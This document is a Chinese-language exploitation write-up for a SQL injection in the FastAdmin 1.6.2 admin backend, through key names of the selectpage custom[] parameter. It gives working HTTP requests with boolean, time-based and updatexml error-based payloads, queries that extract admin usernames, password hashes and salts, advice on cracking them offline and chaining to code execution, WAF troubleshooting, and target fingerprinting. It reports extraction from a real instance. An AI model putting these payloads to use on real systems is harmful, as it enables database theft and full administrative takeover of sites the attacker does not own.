# FastAdmin 1.6.2 后台 selectpage：custom[] 键名 SQL 注入

## 0. 一句话结论
`Backend::selectpage` 分支把 `custom[<键名>]` 的**键名**原样拼进 SQL 的 WHERE 条件（未做列名白名单/正则过滤），键名中的 `)` 可提前闭合原条件后追加任意表达式。
=> 任意有效后台会话（低权组即可）+ `X-Requested-With: XMLHttpRequest` => 任意 SQL 表达式求值。
=> `app_debug=ON` 时用 `updatexml` 报错回显，一次读出库名/任意表任意字段（含 `fa_admin` 的 username/password/salt）；调试关闭时退化为布尔与时间盲。

关联编号：CVE-2025-14966（按投喂材料登记，未见厂商公告原文）。

## 1. 前置条件
- FastAdmin 1.6.x；实测 `version=1.6.2.20260323`。
- **任意**有效后台账号，不要求管理员。本例用低权组（jiaowu）的普通账号，仅需能进后台并访问该模块。
- 后台入口常被改名（本例 `/<entry>.php`，默认 `admin.php`），需先定位。
- 命中分支需要请求头 `X-Requested-With: XMLHttpRequest`（否则走普通列表渲染，不进 selectpage 处理）。
- 目标需存在使用 `keyField` 的列表接口，如 `/<entry>.php/<module>/<controller>/index`。
- 报错回显要求 `app_debug=ON`（错误页显示完整 SQL 与 SQLSTATE）；关闭时仍可盲注。

## 2. 会话
```http
GET /<entry>.php/index/login HTTP/1.1
Host: <TARGET>
-> 200，取 Set-Cookie: PHPSESSID=<SESSION>，页面内 __token__

POST /<entry>.php/index/login HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<SESSION>

username=<USER>&password=<PASS>&captcha=<CODE>&keeplogin=1&__token__=<TOKEN>
-> 200 {"code":1,"msg":"登录成功!"}
```
登录成功后关键 Cookie 形如 `PHPSESSID=...; keeplogin=2|<ts>|<hash>`，两者带齐。

## 3. 注入点与布尔判据
接口：`GET /<entry>.php/jiaowu/student/index`（本例；换成目标实际模块）

```http
# 基线：custom 键正常，条件不成立
GET /<entry>.php/jiaowu/student/index?keyField=id&custom%5Bid%5D=1 HTTP/1.1
Host: <TARGET>
Cookie: PHPSESSID=<SESSION>; keeplogin=<...>
X-Requested-With: XMLHttpRequest
-> 200，21B，{"list":[],"total":0}
```

```http
# 真分支：键名注入，闭合后追加 and(1=1)
GET /<entry>.php/jiaowu/student/index?keyField=id&custom%5Bid)and(1=1)and(1%5D=1
... 同上头
-> 200，166B，{"total":4,"list":[{"id":33,...},{"id":34,...},{"id":35,...},{"id":36,...}]}
```

```http
# 假分支
GET /<entry>.php/jiaowu/student/index?keyField=id&custom%5Bid)and(1=2)and(1%5D=1
-> 200，21B，{"list":[],"total":0}
```
判据：真分支返回全表行、假分支返回空列表，**响应体长度稳定分叉（166B vs 21B）**，即表达式确实进入 WHERE 并被求值。注意不能只看 HTTP 200，必须比较 `total`/长度。

要点：payload 是 `custom[id)and(<expr>)and(1]=1` —— 键名里含 `)and(expr)and(1`，值恒为 `1`。URL 编码后 `%5B`=`[`、`%5D`=`]`。

## 4. 时间盲（app_debug 关闭时的主力）
```http
GET /<entry>.php/jiaowu/student/index?keyField=id&custom%5Bid)and(sleep(3))and(1%5D=1
-> 实测 42.46s（逐行求值放大）；同键第二次 45s 读超时

GET /<entry>.php/jiaowu/student/index?keyField=id&custom%5Bid)and(sleep(0))and(1%5D=1
-> 0.47s（对照）
```
注意：`sleep(n)` 在 WHERE 里会按扫描行数重复执行，延迟远大于 n 秒；用 `sleep(0)` 做同键对照，避免把网络抖动当注入。同一条 payload 重复打容易超时/被限速，脚本里加间隔并降 sleep 值。

## 5. 报错回显（app_debug=ON，效率最高）
```http
GET /<entry>.php/jiaowu/student/index?keyField=id&custom%5Bid)and(updatexml(1,concat(0x7e,database()),1))and(1%5D=1
-> HTTP 500，约 46KB 调试页
   SQLSTATE[22032]: ... XPATH syntax error: '~<DBNAME>'
```
同样可用 `extractvalue(1,concat(0x7e,<expr>))`，或 `and(updatexml(...))`。

读任意表（以 `fa_admin` 为例）：
```sql
(select username from fa_admin limit 1)                     -- 管理员账号
(select password from fa_admin limit 1)                     -- 口令哈希（口令散列）
(select salt     from fa_admin limit 1)                     -- 盐
(select status   from fa_admin limit 1)                     -- 状态
(select count(*) from fa_admin)                             -- 管理员数量
```
实测该实例读出：1 号管理员 `username=<REDACTED>`、`password=<REDACTED>`（32 位小写 hex）、`salt=<REDACTED>`、`status=normal`、`count(*)=6`。
- XPATH 报错串可回显长度有限（约 32 字符），长字段（哈希/长文本）要用 `substr(expr,1,20)`、`substr(expr,21,20)` 分块取。
- 一次只取一个标量，子查询返回多行会报 `Subquery returns more than 1 row`（这也是判据之一）。

## 6. 拿到 admin 哈希之后
FastAdmin 口令校验为 md5(md5(明文)+salt) 类组合（按版本核对 `application/common/library/Auth.php`），可用字典离线撞；撞出后直接登超管后台，接「后台插件安装 → 任意 zip → include 执行」等既有链。
另：`select \`group\` from fa_admin` 会报 `1054 Unknown column 'group'` —— 该版本权限组在 `fa_auth_group_access`，别在 fa_admin 上找 group 列。

## 7. 失败原因清单
| 现象 | 原因 |
|---|---|
| 带 `custom[...]` 返回正常列表，真/假分支无差异 | 缺 `X-Requested-With: XMLHttpRequest`，没进 selectpage 分支 |
| 302 到登录页 / 返回「请先登录」 | 会话失效、keeplogin 没带、后台入口路径改错 |
| 403 / WAF 拦截页 | 有 WAF（宝塔/云 WAF）拦了括号与关键字，先做指纹再决定是否编码绕过；被拦的 403 不等于无注入 |
| 真分支有数据但假分支也有数据 | 该接口的 dataLimit/条件本身就把行全带出，换一个带 `keyField` 的查询条件更精确的接口 |
| 无 SQL 报错、只有盲注可用 | `app_debug=OFF`，改用布尔二分 / sleep 时间盲 |
| `Subquery returns more than 1 row` | 子查询未加 `limit 1` |
| 报错只回显几十字节 | XPATH 报错长度上限，改 `substr` 分块 |
| 布尔结果始终不变 | payload 里 `)` 数量不匹配（闭合失败变成语法错误，被 ThinkPHP 转成统一错误页），先用 `and(1=1)`/`and(1=2)` 校准括号 |

## 8. 指纹
- 后台 URL 形如 `/<随机名>.php/index/login`，接口返回 `{"code":..,"msg":..,"data":..}`。
- 静态资源 `/assets/js/require.js`、`/assets/libs/fastadmin-*`；响应头含 `ThinkPHP` 特征（视配置）。
- 列表页下拉筛选请求带 `keyField=`、`custom[...]`、`X-Requested-With: XMLHttpRequest` —— 抓包见这三件套即优先测本漏洞。
- 版本可从后台首页/`/index/index` 的 `version` 字段或 `/assets/js/backend.js` 的版本注释确认。